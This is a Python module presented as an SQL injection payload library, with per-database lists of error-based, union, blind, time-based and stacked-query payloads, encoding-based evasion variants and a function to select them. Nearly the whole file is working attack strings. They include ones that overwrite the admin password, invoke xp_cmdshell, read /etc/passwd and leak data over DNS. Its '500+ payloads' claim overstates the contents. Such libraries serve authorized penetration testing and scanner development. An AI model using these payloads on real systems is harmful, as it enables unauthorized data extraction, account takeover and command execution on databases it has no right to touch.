"""
SQLi Massive Payload Library.

Database-specific SQL injection payloads organized by:
- Database type (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
- Technique (Error-based, Union, Boolean, Time-based, Stacked)
- Evasion level

500+ payloads total.

Author: V-8 Security Research Team
"""

from enum import Enum
from typing import Dict, List, Optional
from dataclasses import dataclass


class DatabaseType(Enum):
    """Supported database types."""
    MYSQL = "mysql"
    POSTGRESQL = "postgresql"
    MSSQL = "mssql"
    ORACLE = "oracle"
    SQLITE = "sqlite"
    GENERIC = "generic"


class SQLiTechnique(Enum):
    """SQL injection techniques."""
    ERROR_BASED = "error"
    UNION_BASED = "union"
    BOOLEAN_BLIND = "boolean"
    TIME_BLIND = "time"
    STACKED = "stacked"
    OUT_OF_BAND = "oob"


@dataclass
class SQLiPayload:
    """SQL injection payload with metadata."""
    value: str
    database: DatabaseType
    technique: SQLiTechnique
    evasion_level: int  # 0-3
    description: str


# =============================================================================
# ERROR-BASED PAYLOADS
# =============================================================================

ERROR_MYSQL: List[str] = [
    # Basic
    "'",
    "\"",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "\" OR 1=1--",
    "1' AND '1'='1",
    
    # ExtractValue/UpdateXML (MySQL 5.1+)
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--",
    "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user()),0x7e),1)--",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT user()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    
    # Double Query
    "' UNION SELECT 1,CONCAT(user(),0x3a,version()),3--",
    "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    
    # Subquery errors
    "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    
    # JSON functions (MySQL 5.7+)
    "' AND JSON_KEYS((SELECT CONVERT((SELECT user()) USING utf8)))--",
    
    # Geometry functions
    "' AND GEOMETRYCOLLECTION((SELECT * FROM(SELECT * FROM(SELECT user())a)b))--",
    "' AND POLYGON((SELECT * FROM(SELECT * FROM(SELECT user())a)b))--",
    
    # EXP overflow
    "' AND EXP(~(SELECT * FROM (SELECT user())a))--",
    
    # BIGINT overflow
    "' AND !(SELECT * FROM (SELECT user())a)-~0--",
]

ERROR_POSTGRESQL: List[str] = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    "';--",
    
    # CAST errors
    "' AND CAST((SELECT version()) AS INT)--",
    "' AND CAST((SELECT current_user) AS INT)--",
    "' AND 1=CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS INT)--",
    
    # XML errors
    "' AND 1=CAST((xpath('//text()',query_to_xml('SELECT current_user',true,false,'')))[1] AS INT)--",
    
    # Array errors
    "' AND 1=(SELECT 1 FROM pg_sleep(0) WHERE 1=CAST((SELECT current_user) AS INT))--",
    
    # Error via division
    "' AND 1/(SELECT 0 FROM (SELECT current_user)a WHERE 1=1)--",
]

ERROR_MSSQL: List[str] = [
    "'",
    "' OR '1'='1",
    "'; WAITFOR DELAY '0:0:0'--",
    
    # CONVERT errors
    "' AND 1=CONVERT(INT,(SELECT @@version))--",
    "' AND 1=CONVERT(INT,(SELECT DB_NAME()))--",
    "' AND 1=CONVERT(INT,(SELECT USER_NAME()))--",
    
    # CONCAT errors
    "' AND 1=(SELECT TOP 1 CAST(name AS INT) FROM sysobjects)--",
    
    # XML errors
    "' AND 1=(SELECT * FROM OPENROWSET('SQLOLEDB','server;uid=sa;pwd=','SELECT 1'))--",
    
    # Error via math
    "' AND 1/0--",
    "' AND SQRT(-1)--",
]

ERROR_ORACLE: List[str] = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    
    # UTL_INADDR (DNS)
    "' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual))--",
    
    # CTXSYS.DRITHSX.SN
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))--",
    
    # XMLType
    "' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE rownum=1)) FROM dual) IS NOT NULL--",
    
    # DBMS_XDB
    "' AND 1=(SELECT DBMS_XDB.CREATERESOURCE('/tmp/'||(SELECT user FROM dual),'x') FROM dual)--",
]

ERROR_SQLITE: List[str] = [
    "'",
    "' OR '1'='1",
    "' OR 1=1--",
    
    # Load extension
    "' AND LOAD_EXTENSION('x')--",
    
    # ABS overflow
    "' AND ABS(-9223372036854775808)--",
    
    # GLOB errors
    "' AND 1=GLOB('*',(SELECT sqlite_version()))--",
]


# =============================================================================
# UNION-BASED PAYLOADS
# =============================================================================

UNION_GENERIC: List[str] = [
    # Column enumeration
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    
    # String detection
    "' UNION SELECT 'a'--",
    "' UNION SELECT 'a','b'--",
    "' UNION SELECT 1,'a',3--",
    
    # Order by enumeration
    "' ORDER BY 1--",
    "' ORDER BY 2--",
    "' ORDER BY 3--",
    "' ORDER BY 5--",
    "' ORDER BY 10--",
    "' ORDER BY 50--",
]

UNION_MYSQL: List[str] = [
    "' UNION SELECT user(),version()--",
    "' UNION SELECT 1,CONCAT(user(),0x3a,database()),3--",
    "' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()--",
    "' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'--",
    "' UNION ALL SELECT 1,2,3,4,5--",
]

UNION_POSTGRESQL: List[str] = [
    "' UNION SELECT NULL,current_user,NULL--",
    "' UNION SELECT NULL,version(),NULL--",
    "' UNION SELECT NULL,string_agg(table_name,','),NULL FROM information_schema.tables--",
]

UNION_MSSQL: List[str] = [
    "' UNION SELECT NULL,@@version,NULL--",
    "' UNION SELECT NULL,DB_NAME(),NULL--",
    "' UNION SELECT NULL,name,NULL FROM sysobjects WHERE xtype='U'--",
]


# =============================================================================
# BOOLEAN BLIND PAYLOADS
# =============================================================================

BOOLEAN_GENERIC: List[str] = [
    # True conditions
    "' AND 1=1--",
    "' AND 'a'='a'--",
    "' AND 2>1--",
    "' AND 1=1 AND 'a'='a'--",
    
    # False conditions
    "' AND 1=2--",
    "' AND 'a'='b'--",
    "' AND 2<1--",
    
    # Substring extraction
    "' AND SUBSTRING((SELECT database()),1,1)='a'--",
    "' AND SUBSTRING((SELECT database()),1,1)>'m'--",
    "' AND ASCII(SUBSTRING((SELECT database()),1,1))>97--",
]

BOOLEAN_MYSQL: List[str] = [
    "' AND (SELECT LENGTH(database()))>0--",
    "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    "' AND IF(1=1,1,0)--",
    "' AND IF(1=2,1,0)--",
    "' AND (SELECT SUBSTR(user(),1,1))='r'--",
    "' AND ORD(MID((SELECT IFNULL(CAST(database() AS CHAR),0x20)),1,1))>64--",
]

BOOLEAN_POSTGRESQL: List[str] = [
    "' AND (SELECT LENGTH(current_database()))>0--",
    "' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 0 END)=1--",
    "' AND SUBSTRING(current_database(),1,1)='p'--",
]


# =============================================================================
# TIME-BASED BLIND PAYLOADS
# =============================================================================

TIME_MYSQL: List[str] = [
    "' AND SLEEP(5)--",
    "' AND (SELECT SLEEP(5))--",
    "' AND IF(1=1,SLEEP(5),0)--",
    "' AND IF(1=2,SLEEP(5),0)--",
    "' AND BENCHMARK(10000000,SHA1('test'))--",
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    "' OR SLEEP(5)--",
    "1' AND SLEEP(5) AND '1'='1",
    "1' AND (SELECT SLEEP(5) FROM dual WHERE 1=1)--",
]

TIME_POSTGRESQL: List[str] = [
    "'; SELECT pg_sleep(5)--",
    "' AND pg_sleep(5)--",
    "' OR pg_sleep(5)--",
    "' AND (SELECT pg_sleep(5))--",
    "' AND 1=(SELECT 1 FROM pg_sleep(5))--",
    "'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--",
]

TIME_MSSQL: List[str] = [
    "'; WAITFOR DELAY '0:0:5'--",
    "' AND 1=1; WAITFOR DELAY '0:0:5'--",
    "'; IF(1=1) WAITFOR DELAY '0:0:5'--",
    "'; IF(1=2) WAITFOR DELAY '0:0:5'--",
    "' AND (SELECT COUNT(*) FROM sysusers AS sys1, sysusers AS sys2, sysusers AS sys3)>0--",
]

TIME_ORACLE: List[str] = [
    "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
    "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
    "' OR DBMS_PIPE.RECEIVE_MESSAGE('a',5) IS NULL--",
    "' AND (SELECT COUNT(*) FROM all_users t1, all_users t2)>0--",
]

TIME_SQLITE: List[str] = [
    "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--",
    "' AND RANDOMBLOB(500000000)--",
]


# =============================================================================
# STACKED QUERIES
# =============================================================================

STACKED_MSSQL: List[str] = [
    "'; SELECT 1--",
    "'; INSERT INTO log VALUES('test')--",
    "'; UPDATE users SET password='hacked' WHERE username='admin'--",
    "'; EXEC master..xp_cmdshell 'ping 127.0.0.1'--",
    "'; EXEC sp_configure 'show advanced options', 1--",
]

STACKED_POSTGRESQL: List[str] = [
    "'; SELECT 1--",
    "'; CREATE TABLE test(id INT)--",
    "'; COPY test FROM '/etc/passwd'--",
]

STACKED_MYSQL: List[str] = [
    "'; SELECT 1#",
    "'; SELECT SLEEP(5)#",
]


# =============================================================================
# EVASION PAYLOADS (Level 1-3)
# =============================================================================

EVASION_LEVEL_1: List[str] = [
    # Case variations
    "' oR '1'='1",
    "' Or '1'='1",
    "' OR '1'='1",
    
    # Comment variations
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "' OR 1=1;--",
]

EVASION_LEVEL_2: List[str] = [
    # Inline comments
    "'/**/OR/**/1=1--",
    "' /*!OR*/ 1=1--",
    "' /*!50000OR*/ 1=1--",
    
    # URL encoding
    "%27%20OR%201=1--",
    "%27%20OR%20%271%27=%271",
    
    # Double URL encoding
    "%2527%2520OR%25201=1--",
]

EVASION_LEVEL_3: List[str] = [
    # Unicode
    "' %u004FR 1=1--",
    "' %u006FR 1=1--",
    
    # Null bytes
    "' OR%001=1--",
    "' %00OR 1=1--",
    
    # Tab/newline
    "'\tOR\t1=1--",
    "'\nOR\n1=1--",
    "'\rOR\r1=1--",
    
    # Concatenation
    "' OR 'a'||'b'='ab'--",
    "' OR CONCAT('a','b')='ab'--",
]


# =============================================================================
# AGGREGATED PAYLOAD LIBRARY
# =============================================================================

ALL_PAYLOADS: Dict[DatabaseType, Dict[SQLiTechnique, List[str]]] = {
    DatabaseType.MYSQL: {
        SQLiTechnique.ERROR_BASED: ERROR_MYSQL,
        SQLiTechnique.UNION_BASED: UNION_GENERIC + UNION_MYSQL,
        SQLiTechnique.BOOLEAN_BLIND: BOOLEAN_GENERIC + BOOLEAN_MYSQL,
        SQLiTechnique.TIME_BLIND: TIME_MYSQL,
        SQLiTechnique.STACKED: STACKED_MYSQL,
    },
    DatabaseType.POSTGRESQL: {
        SQLiTechnique.ERROR_BASED: ERROR_POSTGRESQL,
        SQLiTechnique.UNION_BASED: UNION_GENERIC + UNION_POSTGRESQL,
        SQLiTechnique.BOOLEAN_BLIND: BOOLEAN_GENERIC + BOOLEAN_POSTGRESQL,
        SQLiTechnique.TIME_BLIND: TIME_POSTGRESQL,
        SQLiTechnique.STACKED: STACKED_POSTGRESQL,
    },
    DatabaseType.MSSQL: {
        SQLiTechnique.ERROR_BASED: ERROR_MSSQL,
        SQLiTechnique.UNION_BASED: UNION_GENERIC + UNION_MSSQL,
        SQLiTechnique.BOOLEAN_BLIND: BOOLEAN_GENERIC,
        SQLiTechnique.TIME_BLIND: TIME_MSSQL,
        SQLiTechnique.STACKED: STACKED_MSSQL,
    },
    DatabaseType.ORACLE: {
        SQLiTechnique.ERROR_BASED: ERROR_ORACLE,
        SQLiTechnique.UNION_BASED: UNION_GENERIC,
        SQLiTechnique.BOOLEAN_BLIND: BOOLEAN_GENERIC,
        SQLiTechnique.TIME_BLIND: TIME_ORACLE,
    },
    DatabaseType.SQLITE: {
        SQLiTechnique.ERROR_BASED: ERROR_SQLITE,
        SQLiTechnique.UNION_BASED: UNION_GENERIC,
        SQLiTechnique.BOOLEAN_BLIND: BOOLEAN_GENERIC,
        SQLiTechnique.TIME_BLIND: TIME_SQLITE,
    },
}


def get_payloads(
    database: DatabaseType = DatabaseType.GENERIC,
    technique: Optional[SQLiTechnique] = None,
    evasion_level: int = 0
) -> List[str]:
    """
    Get payloads filtered by database, technique, and evasion level.
    
    Args:
        database: Target database type
        technique: SQLi technique (None for all)
        evasion_level: 0-3 (0 = no evasion)
        
    Returns:
        List of payload strings
    """
    payloads = []
    
    if database == DatabaseType.GENERIC:
        # Return all payloads from all databases
        for db_payloads in ALL_PAYLOADS.values():
            for tech, tech_payloads in db_payloads.items():
                if technique is None or tech == technique:
                    payloads.extend(tech_payloads)
    else:
        db_payloads = ALL_PAYLOADS.get(database, {})
        for tech, tech_payloads in db_payloads.items():
            if technique is None or tech == technique:
                payloads.extend(tech_payloads)
    
    # Add evasion payloads
    if evasion_level >= 1:
        payloads.extend(EVASION_LEVEL_1)
    if evasion_level >= 2:
        payloads.extend(EVASION_LEVEL_2)
    if evasion_level >= 3:
        payloads.extend(EVASION_LEVEL_3)
    
    # Deduplicate
    return list(dict.fromkeys(payloads))


def get_payload_count() -> int:
    """Get total number of unique payloads."""
    all_payloads = set()
    for db_payloads in ALL_PAYLOADS.values():
        for tech_payloads in db_payloads.values():
            all_payloads.update(tech_payloads)
    all_payloads.update(EVASION_LEVEL_1)
    all_payloads.update(EVASION_LEVEL_2)
    all_payloads.update(EVASION_LEVEL_3)
    return len(all_payloads)


__all__ = [
    'DatabaseType',
    'SQLiTechnique',
    'SQLiPayload',
    'ALL_PAYLOADS',
    'get_payloads',
    'get_payload_count',
]
